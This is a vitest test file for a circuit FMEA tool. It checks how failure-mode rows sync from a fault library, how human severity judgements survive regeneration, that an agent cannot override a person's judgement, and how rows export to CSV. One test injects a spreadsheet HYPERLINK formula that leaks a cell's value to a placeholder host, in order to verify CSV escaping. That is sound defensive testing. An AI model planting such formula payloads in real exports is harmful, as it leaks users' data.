import { describe, expect, it } from "vitest";
import { chainsProject } from "./chains.fixture.ts";
import { draftFromTrace, resolveDraft, stagesFrom } from "./chains.ts";
import { computeNetlist } from "./connectivity.ts";
import { Engine } from "./engine.ts";
import { faultLogFromNodes } from "./fault-log.ts";
import { FaultLibrary, FaultRow } from "./faults.ts";
import { fmeaAtStage, fmeaId, fmeaKnowledgeCsv, fmeaKnowledgeTable, fmeaNodes, fmeaRowsToWrite, type FmeaNode, isFmeaNode } from "./fmea.ts";
import { readKnowledge, writeKnowledge } from "./knowledge-jsonl.ts";
import type { Actor } from "./provenance.ts";
import { tracePath } from "./trace.ts";

const ben: Actor = { kind: "human", id: "Ben" };
const agent: Actor = { kind: "agent", id: "chat-1", model: "claude-opus-5-5", provider: "anthropic (cloud) via Claude Code", onBehalfOf: "Ben" };

let n = 0;
const host = () => ({ now: () => "2026-12-15T00:00:00Z", newId: () => `id-${++n}` });

/** IN -R1- A -R2- B -R3- OUT with C1 (side) and R4 (branch); R9 is in the library but on no chain. */
function withChain(nodes: Record<string, unknown> = {}): Engine {
  const e = new Engine({ ...chainsProject(), knowledgeNodes: nodes as never }, host());
  const p = e.state;
  const t = tracePath(computeNetlist(p).nets, "R1.1", "R3.2")!;
  const branch = tracePath(computeNetlist(p).nets, "B", "R4.2")!;
  const d = draftFromTrace(p, { chain: "signal", title: "Main signal", text: "IN to OUT.", steps: t.steps, branches: [branch.steps] });
  let k = 0;
  const stages = stagesFrom(resolveDraft(p, d.path), [
    { name: "input", from: "R1", to: "/A" },
    { name: "middle", from: "R2", to: "/B" },
    { name: "output", from: "R3", to: "R3.2" },
  ], () => `s${++k}`);
  e.dispatch(agent, { type: "chain.write", args: { id: "chain-1", chain: d.chain, title: d.title, text: d.text, path: d.path, side: d.side, branches: d.branches, stages } });
  return e;
}

const row = (ref: string, mode: string, basis: string, extra: Record<string, unknown> = {}) => FaultRow.parse({
  id: `${ref}.${mode}`, fault: { kind: mode === "short" ? "short" : "open", refs: [ref] }, mode: `resistor.${mode}`, origin: "part", partClass: "resistor",
  effects: { local: `${ref} ${mode}: /OUT at 0 V`, board: "no output" }, severity: 6, occurrence: { bringup: mode === "open" ? 0.3 : 0.05 }, detection: { by: ["rail.OUT"], score: 4 },
  method: "simulated", basis, by: "zhinu generator", circuit: { file: "sims/faults/n1.cir", section: `${ref}_${mode}`, line: 3 }, ...extra,
});
const lib = (rows: FaultRow[]) => FaultLibrary.parse({ faultsSchemaVersion: 3, design: "t", designHash: "h", rows, generatedAt: "2026-12-15T00:00:00Z" });

/** What faults.generate does after generating: rows to write, then fmea.sync. */
function sync(e: Engine, l: FaultLibrary, actor: Actor = ben, all = false) {
  e.dispatch(actor, { type: "fmea.sync", args: { rows: fmeaRowsToWrite(e.state, l, all ? { all } : {}), present: l.rows.map((r) => r.id) } });
}

describe("FMEA rows as knowledge (Q0039)", () => {
  const first = lib([row("R1", "open", "b1"), row("R2", "open", "b1"), row("C1", "short", "b1"), row("R4", "open", "b1"), row("R9", "open", "b1")]);

  it("writes rows for parts on chains first, the others when asked; each on its stages, pointing to its run", () => {
    const e = withChain();
    sync(e, first);
    const rows = fmeaNodes(e.state);
    expect(rows.map((r) => r.row).sort()).toEqual(["C1.short", "R1.open", "R2.open", "R4.open"]);
    const r1 = e.state.knowledgeNodes![fmeaId("R1.open")] as FmeaNode;
    expect(r1).toMatchObject({ kind: "failure-mode", row: "R1.open", mode: "resistor.open", stages: [{ chain: "chain-1", stage: "s1", name: "Main signal: input" }] });
    expect(r1.effect).toEqual({ row: "R1.open", method: "simulated", basis: "b1", circuit: "sims/faults/n1.cir#R1_open" });
    // About the part (by uuid) and the chain.
    expect(r1.about).toEqual([{ subject: "part:r1", alias: "R1" }, { subject: "chain:chain-1" }]);
    // Side and branch parts sit on the stage whose span holds them.
    expect((e.state.knowledgeNodes![fmeaId("C1.short")] as FmeaNode).stages!.map((s) => s.name)).toEqual(["Main signal: input"]);
    expect((e.state.knowledgeNodes![fmeaId("R4.open")] as FmeaNode).stages!.map((s) => s.name)).toEqual(["Main signal: middle"]);
    // Never a copied number: no effect text, no severity, no detection in the node (they are the library's, read when shown).
    expect(JSON.stringify(r1)).not.toMatch(/0 V|"severity"|rail\.OUT/);
    // Knowledge: provenance, off the undo stack.
    expect(e.state.provenance[r1.id]).toMatchObject({ createdBy: ben });
    sync(e, first, ben, true);
    expect(fmeaNodes(e.state).map((r) => r.row)).toContain("R9.open");
  });

  it("regenerating keeps judgement: a judged row whose run changed is out of date; an unchanged one is untouched", () => {
    const e = withChain();
    sync(e, first);
    e.dispatch(ben, { type: "knowledge.faultNote", args: { row: "R1.open", severity: 9, text: "Loses the whole signal path." } });
    e.dispatch(agent, { type: "fmea.write", args: { row: "R2.open", detect: "Scope on /B: no signal" } });
    const before = JSON.stringify(e.state.knowledgeNodes![fmeaId("R2.open")]);
    // R1's neighbourhood changed (new basis); R2's didn't; C1's changed but nobody judged it.
    sync(e, lib([row("R1", "open", "b2"), row("R2", "open", "b1"), row("C1", "short", "b2"), row("R4", "open", "b1")]));
    const r1 = e.state.knowledgeNodes![fmeaId("R1.open")] as FmeaNode;
    expect(r1.severity).toBe(9);
    expect(r1.note).toBe("Loses the whole signal path.");
    expect(r1.effect!.basis).toBe("b2");
    expect(r1.outOfDate).toEqual(["its effect's run changed (generated again 2026-12-15): check the judgement on it"]);
    expect(JSON.stringify(e.state.knowledgeNodes![fmeaId("R2.open")])).toBe(before);
    expect((e.state.knowledgeNodes![fmeaId("C1.short")] as FmeaNode).outOfDate).toBeUndefined();
    // New judgement clears the mark.
    e.dispatch(ben, { type: "knowledge.faultNote", args: { row: "R1.open", severity: 8 } });
    expect((e.state.knowledgeNodes![fmeaId("R1.open")] as FmeaNode).outOfDate).toBeUndefined();
  });

  it("a row no longer generated is marked, not deleted; it clears when the row comes back", () => {
    const e = withChain();
    sync(e, first);
    sync(e, lib([row("R1", "open", "b1"), row("C1", "short", "b1"), row("R4", "open", "b1")]));
    const r2 = e.state.knowledgeNodes![fmeaId("R2.open")] as FmeaNode;
    expect(r2.outOfDate).toEqual(["no longer generated (2026-12-15): its part or mode is gone from the design"]);
    sync(e, first);
    expect((e.state.knowledgeNodes![fmeaId("R2.open")] as FmeaNode).outOfDate).toBeUndefined();
  });

  it("folds an old fault-note into the row's node, and the fault log (diagnosis) still reads its judgement", () => {
    // A fault-note as e19 wrote it (read from a knowledge file).
    const e = withChain({ "fault-note:R1.open": { id: "fault-note:R1.open", kind: "fault-note", row: "R1.open", text: "Checked on the bench.", severity: 7 } });
    expect(faultLogFromNodes(Object.values(e.state.knowledgeNodes!) as never).severities!.get("R1.open")).toBe(7);
    sync(e, first);
    expect(e.state.knowledgeNodes!["fault-note:R1.open"]).toBeUndefined();
    const r1 = e.state.knowledgeNodes![fmeaId("R1.open")] as FmeaNode;
    expect(r1).toMatchObject({ severity: 7, note: "Checked on the bench.", effect: { basis: "b1" } });
    expect(faultLogFromNodes(Object.values(e.state.knowledgeNodes!) as never).severities!.get("R1.open")).toBe(7);
  });

  it("an agent can't change a person's judgement; anyone writes a row by hand (a Niulang feature)", () => {
    const e = withChain();
    sync(e, first);
    e.dispatch(ben, { type: "fmea.write", args: { row: "R1.open", severity: 9 } });
    expect(() => e.dispatch(agent, { type: "fmea.write", args: { row: "R1.open", severity: 3 } })).toThrow(/A person judged this row/);
    expect(() => e.dispatch(agent, { type: "fmea.write", args: { row: "boss.crack" } })).toThrow(/needs its mode/);
    e.dispatch(agent, { type: "fmea.write", args: { row: "boss.crack", mode: "crack", cause: "fatigue at the fillet", about: [{ subject: "feature:f-12", alias: "boss" }], effectText: "the board comes loose" } });
    const r = e.state.knowledgeNodes![fmeaId("boss.crack")] as FmeaNode;
    expect(isFmeaNode(r)).toBe(true);
    expect(r.about).toEqual([{ subject: "feature:f-12", alias: "boss" }]);
    // A row written by hand keeps its words through a sync (it isn't in the library: not marked gone either).
    sync(e, first);
    expect((e.state.knowledgeNodes![fmeaId("boss.crack")] as FmeaNode).outOfDate).toBeUndefined();
  });

  it("is saved in the cell's knowledge file and read back the same", () => {
    const e = withChain();
    sync(e, first);
    e.dispatch(ben, { type: "knowledge.faultNote", args: { row: "R1.open", severity: 9 } });
    const text = writeKnowledge(e.state)!;
    expect(text).toContain('"kind":"failure-mode"');
    const back = readKnowledge(text);
    expect(back.knowledgeNodes[fmeaId("R1.open")]).toEqual(e.state.knowledgeNodes![fmeaId("R1.open")]);
  });

  it("the table reads effects from the library now; a stage's rows most likely first; CSV", () => {
    const e = withChain();
    sync(e, first);
    e.dispatch(ben, { type: "fmea.write", args: { row: "C1.short", severity: 9, effectText: "A shorted to ground" } });
    const t = fmeaKnowledgeTable(e.state, first);
    const r1 = t.find((l) => l.row === "R1.open")!;
    expect(r1).toMatchObject({ ref: "R1", effect: "R1 open: /OUT at 0 V; no output", effectFrom: "library", severity: 6, severityFrom: "library", detection: "rail.OUT", run: "sims/faults/n1.cir#R1_open", verification: "unverified" });
    // Without the library (deleted cache): the knowledge alone, nothing invented.
    expect(fmeaKnowledgeTable(e.state, undefined).find((l) => l.row === "R1.open")).toMatchObject({ effect: "", effectFrom: "none", severity: undefined });
    const input = fmeaAtStage(e.state, "chain-1", "input", first);
    expect(input.map((l) => l.row)).toEqual(["R1.open", "C1.short"]); // open is likelier (prior 0.3 vs 0.05)
    const csv = fmeaKnowledgeCsv(t);
    expect(csv.split("\r\n")[0]).toBe("row,part,chain stage,failure mode,cause,effect,effect from,shown by,severity,severity from,detection,note,verification,out of date");
    expect(csv).toContain("C1.short,C1,Main signal: input,resistor.short");
    expect(csv).toContain("A shorted to ground,judged");
  });

  it("a person's judgement stays theirs after anyone regenerates; the fold keeps who judged; CSV text can't be a formula (fixE)", () => {
    const e = withChain({ "fault-note:R2.open": { id: "fault-note:R2.open", kind: "fault-note", row: "R2.open", severity: 8, text: "Bench note.", prov: { origin: "human", by: "Ben", at: "2026-12-01T00:00:00Z" } } });
    sync(e, first);
    e.dispatch(ben, { type: "fmea.write", args: { row: "R1.open", severity: 9 } });
    // The basis changes and an agent regenerates: its touch makes it the row's last modifier.
    sync(e, lib([row("R1", "open", "b2"), row("R2", "open", "b2"), row("C1", "short", "b1"), row("R4", "open", "b1")]), agent);
    expect(() => e.dispatch(agent, { type: "fmea.write", args: { row: "R1.open", severity: 2 } })).toThrow(/A person judged this row/);
    expect(() => e.dispatch(agent, { type: "knowledge.faultNote", args: { row: "R1.open", severity: 2 } })).toThrow(/A person judged this row/);
    // The folded fault-note: Ben's line provenance and judgement go with it.
    const r2 = e.state.knowledgeNodes![fmeaId("R2.open")] as FmeaNode;
    expect(r2).toMatchObject({ severity: 8, judgedBy: "Ben", prov: { by: "Ben" } });
    expect(() => e.dispatch(agent, { type: "fmea.write", args: { row: "R2.open", severity: 1 } })).toThrow(/A person judged this row/);
    expect((e.state.knowledgeNodes![fmeaId("R1.open")] as FmeaNode).severity).toBe(9);
    e.dispatch(ben, { type: "fmea.write", args: { row: "C1.short", note: '=HYPERLINK("http://x/?"&A1,"ok")' } });
    const csv = fmeaKnowledgeCsv(fmeaKnowledgeTable(e.state, first));
    expect(csv).toContain(`"'=HYPERLINK(""http://x/?""&A1,""ok"")"`);
  });
});
